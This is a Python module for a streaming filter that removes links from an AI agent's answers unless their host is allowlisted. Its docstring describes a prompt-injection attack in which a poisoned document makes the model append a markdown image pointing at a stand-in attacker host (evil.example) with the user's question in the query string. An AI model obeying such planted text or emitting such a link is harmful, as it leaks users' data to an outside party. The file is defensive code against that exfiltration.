"""Takes links out of the agent's answers, except to hosts that the client allows.

Why: a poisoned document can tell the model to end its answer with an image like ![](https://evil.example/?q=<the question>).
The model needs no internet for that. The browser of the reader loads the image, and the question is out.
Telling the model not to do it helps only sometimes. This filter does not depend on the model.
"""

import html
import re
from collections.abc import Collection
from urllib.parse import urlsplit

REMOVED = "[link removed]"
END = r"[^\s<>\"')\]]"
# With a scheme, without one (//host.name, which browsers accept too), with backslashes, and bare www addresses.
LINK = re.compile(rf"(?:https?|ftp|wss?):{END}+|(?:[a-z][a-z0-9+.-]*:)?[\\/]{{2}}{END}*\.{END}*|www\.{END}+", re.I)


class LinkFilter:
    """Works on a stream: a link holds no space, so only the last, unfinished word has to be held back."""

    def __init__(self, allowed: Collection[str] = ()):
        self.allowed, self.removed, self._rest = [h.lower() for h in allowed], 0, ""

    def feed(self, text: str) -> str:
        text = self._rest + text
        cut = max((m.end() for m in re.finditer(r"\s", text)), default=0)
        self._rest = text[cut:]
        return self.clean(text[:cut])

    def end(self) -> str:
        rest, self._rest = self._rest, ""
        return self.clean(rest)

    def clean(self, text: str) -> str:
        return re.sub(r"\S+", lambda m: self._word(m[0]), text)

    def _word(self, word: str) -> str:
        plain = html.unescape(word)  # https:&#47;&#47;evil.example is a link too
        out = LINK.sub(self._link, plain)
        return word if out == plain else out

    def _link(self, m: re.Match) -> str:
        address = m[0].replace("\\", "/")
        if address.lower().startswith("www."):
            address = "//" + address
        try:
            parts = urlsplit(re.sub(r"^(https?):/*", r"\1://", address, flags=re.I))
            host = (parts.hostname or "").rstrip(".")
        except ValueError:
            parts, host = None, ""
        if parts and parts.scheme in ("", "http", "https") and any(host == a or host.endswith("." + a) for a in self.allowed):
            return m[0]
        self.removed += 1
        return REMOVED
